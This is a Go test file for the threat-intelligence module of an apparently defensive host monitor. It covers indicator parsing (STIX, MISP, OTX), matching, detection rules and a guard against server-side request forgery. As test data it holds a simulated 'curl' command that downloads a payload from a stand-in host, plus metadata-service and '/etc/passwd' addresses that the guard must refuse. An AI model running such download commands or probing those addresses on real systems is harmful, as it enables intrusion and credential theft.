package intel

import (
	"context"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/philonitor/philonitor/internal/detect"
	"github.com/philonitor/philonitor/internal/event"
	"github.com/philonitor/philonitor/internal/proc"
)

func TestClassifyAndStore(t *testing.T) {
	for v, want := range map[string]Kind{
		"1.2.3.4": KindIP, "10.0.0.0/8": KindCIDR, "evil.example.com": KindDomain,
		"http://Evil.com/a/": KindURL, "d41d8cd98f00b204e9800998ecf8427e": KindMD5,
		strings.Repeat("a", 40): KindSHA1, strings.Repeat("b", 64): KindSHA256,
		"1.2.3": "", "hello": "", "x.y": "", "readme.txt": KindDomain,
	} {
		if got := Classify(v); got != want {
			t.Errorf("Classify(%q) = %q, want %q", v, got, want)
		}
	}
	s := NewStore()
	s.Add(Indicator{Kind: KindIP, Value: "203.0.113.7"})
	s.Add(Indicator{Kind: KindCIDR, Value: "198.51.100.0/24"})
	s.Add(Indicator{Kind: KindDomain, Value: "Evil.Example."})
	s.Add(Indicator{Kind: KindURL, Value: "HTTP://evil.example/payload.sh"})
	s.Add(Indicator{Kind: KindSHA256, Value: strings.Repeat("C", 64)})
	if s.Add(Indicator{Kind: KindIP, Value: "0.0.0.0"}) || s.Add(Indicator{Kind: KindCIDR, Value: "0.0.0.0/0"}) {
		t.Error("placeholder/huge ranges must be rejected")
	}
	if len(s.MatchIP(netip.MustParseAddr("203.0.113.7"))) != 1 || len(s.MatchIP(netip.MustParseAddr("198.51.100.9"))) != 1 {
		t.Error("ip/cidr match")
	}
	if len(s.MatchIP(netip.MustParseAddr("::ffff:203.0.113.7"))) != 1 {
		t.Error("v4-mapped match")
	}
	if len(s.MatchDomain("cdn.evil.example")) != 1 || len(s.MatchDomain("example")) != 0 || len(s.MatchDomain("notevil.example")) != 0 {
		t.Error("domain match")
	}
	if len(s.MatchURL("http://EVIL.example/payload.sh#x")) != 1 {
		t.Error("url match")
	}
	if len(s.MatchHash(strings.Repeat("c", 64))) != 1 {
		t.Error("hash match")
	}
}

func TestParseFormats(t *testing.T) {
	text := "# abuse.ch style\n\"2024-01-01\",\"http://bad.example/x.sh\",\"online\"\n203.0.113.9:443\n0.0.0.0 ads.example.net\n"
	inds, _, err := Parse([]byte(text), "t")
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]Kind{}
	for _, i := range inds {
		got[i.Value] = i.Kind
	}
	if got["http://bad.example/x.sh"] != KindURL || got["ads.example.net"] != KindDomain {
		t.Errorf("text: %v", got)
	}

	stix := `{"type":"bundle","id":"bundle--1","objects":[
	 {"type":"indicator","name":"C2","pattern_type":"stix","labels":["malicious-activity"],
	  "pattern":"[ipv4-addr:value = '203.0.113.5'] OR [domain-name:value = 'c2.example'] OR [file:hashes.'SHA-256' = '` + strings.Repeat("d", 64) + `']",
	  "external_references":[{"source_name":"mitre-attack","external_id":"T1071"}]},
	 {"type":"indicator","name":"yr","pattern_type":"yara","pattern":"rule x { condition: true }"},
	 {"type":"url","value":"https://drop.example/a"}]}`
	inds, yara, err := Parse([]byte(stix), "stix")
	if err != nil {
		t.Fatal(err)
	}
	if len(inds) != 4 || len(yara) != 1 || inds[0].MITRE[0] != "T1071" {
		t.Errorf("stix: %+v %+v", inds, yara)
	}

	misp := `{"Event":{"info":"Campaign X","Tag":[{"name":"misp-galaxy:mitre-attack-pattern=\"Ingress Tool Transfer - T1105\""}],
	 "Attribute":[{"type":"ip-dst","value":"203.0.113.6","to_ids":true},{"type":"domain|ip","value":"m.example|203.0.113.8","to_ids":true},
	  {"type":"comment","value":"x"},{"type":"md5","value":"00000000000000000000000000000000","to_ids":false},
	  {"type":"yara","value":"rule y { condition: false }","to_ids":true}],
	 "Object":[{"Attribute":[{"type":"sha1","value":"` + strings.Repeat("e", 40) + `","to_ids":true}]}]}}`
	inds, yara, err = Parse([]byte(misp), "misp")
	if err != nil {
		t.Fatal(err)
	}
	if len(inds) != 4 || len(yara) != 1 || len(inds[0].MITRE) != 1 || inds[0].MITRE[0] != "T1105" {
		t.Errorf("misp: %+v", inds)
	}
}

func TestOTXSync(t *testing.T) {
	var calls atomic.Int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("X-OTX-API-KEY") != "k" {
			http.Error(w, "bad key", http.StatusForbidden)
			return
		}
		n := calls.Add(1)
		if r.URL.Query().Get("modified_since") == "" {
			t.Error("modified_since missing")
		}
		switch r.URL.Query().Get("page") {
		case "":
			if n > 2 { // second sync: nothing new
				w.Write([]byte(`{"results":[],"next":null}`))
				return
			}
			w.Write([]byte(`{"results":[{"id":"p1","name":"Pulse one","tags":["mirai"],"attack_ids":[{"id":"T1498"}],
			  "indicators":[{"indicator":"203.0.113.10","type":"IPv4"},{"indicator":"bot.example","type":"hostname"},
			  {"indicator":"rule_z","type":"YARA","content":"rule z { condition: true }"}]}],
			  "next":"` + "http://" + r.Host + r.URL.Path + `?page=2&modified_since=x"}`))
		case "2":
			w.Write([]byte(`{"results":[{"id":"p2","name":"Pulse two","indicators":[{"indicator":"` + strings.Repeat("f", 64) + `","type":"FileHash-SHA256"},
			  {"indicator":"203.0.113.11","type":"IPv4","is_active":0}]}],"next":null}`))
		}
	}))
	defer srv.Close()
	m := NewManager(Config{OTXKey: "k", OTXBase: srv.URL, CacheDir: t.TempDir()})
	if err := m.Update(context.Background()); err != nil {
		t.Fatal(err)
	}
	s := m.Store()
	if s.Len() != 3 || len(s.Yara) != 1 {
		t.Fatalf("store: %v yara=%d", s.Counts(), len(s.Yara))
	}
	if ms := s.MatchIP(netip.MustParseAddr("203.0.113.10")); len(ms) != 1 || ms[0].Ref != "Pulse one" || ms[0].MITRE[0] != "T1498" {
		t.Errorf("otx ip: %+v", ms)
	}
	// Incremental: cached pulses survive an empty delta, and a fresh
	// manager starts from the cache without network access.
	if err := m.Update(context.Background()); err != nil {
		t.Fatal(err)
	}
	m2 := NewManager(Config{OTXKey: "k", OTXBase: "http://127.0.0.1:1", CacheDir: m.cfg.CacheDir})
	if err := m2.Rebuild(); err != nil || m2.Store().Len() != 3 {
		t.Errorf("rebuild from cache: %v %d", err, m2.Store().Len())
	}
}

func TestURLFeedAndRules(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("203.0.113.20\nhttp://payload.example/x\n"))
	}))
	defer srv.Close()
	m := NewManager(Config{URLs: []string{srv.URL + "/feed.txt?key=secret"}, CacheDir: t.TempDir()})
	if err := m.Update(context.Background()); err != nil {
		t.Fatal(err)
	}
	e := detect.NewEngine(proc.NewTable(), detect.Options{Dedup: time.Minute, NoBuiltin: true, Extra: Rules(m)})
	hdr := func(t event.Type) event.Header {
		return event.Header{Type: t, PID: 5, PPID: 1, Comm: "curl", Time: time.Now()}
	}
	e.Handle(&event.Exec{Header: hdr(event.TypeExec), Filename: "/usr/bin/curl", Args: []string{"curl", "-sO", "http://payload.example/x"}})
	e.Handle(&event.Net{Header: hdr(event.TypeNet), Dir: event.NetConnect, Dst: netip.MustParseAddr("203.0.113.20"), DstPort: 443})
	got := map[string]bool{}
	for len(e.Alerts()) > 0 {
		got[(<-e.Alerts()).Rule.ID] = true
	}
	if !got["INTEL_CMDLINE"] || !got["INTEL_NETWORK"] {
		t.Errorf("alerts: %v", got)
	}
}

func TestSafeRedirect(t *testing.T) {
	mk := func(raw string) *http.Request {
		u, _ := url.Parse(raw)
		return &http.Request{URL: u}
	}
	// Public host: allowed.
	if err := safeRedirect(mk("https://example.com/a"), nil); err != nil {
		t.Fatalf("public redirect rejected: %v", err)
	}
	// SSRF targets: rejected.
	for _, bad := range []string{
		"http://127.0.0.1/latest/meta-data",
		"http://169.254.169.254/",
		"http://10.0.0.5/x",
		"http://[::1]/x",
		"https://0.0.0.0/x",
		"file:///etc/passwd",
	} {
		if err := safeRedirect(mk(bad), nil); err == nil {
			t.Fatalf("expected %s to be refused", bad)
		}
	}
	// Too many hops: rejected.
	via := make([]*http.Request, 5)
	if err := safeRedirect(mk("https://example.com/"), via); err == nil {
		t.Fatal("expected redirect cap to trigger")
	}
}
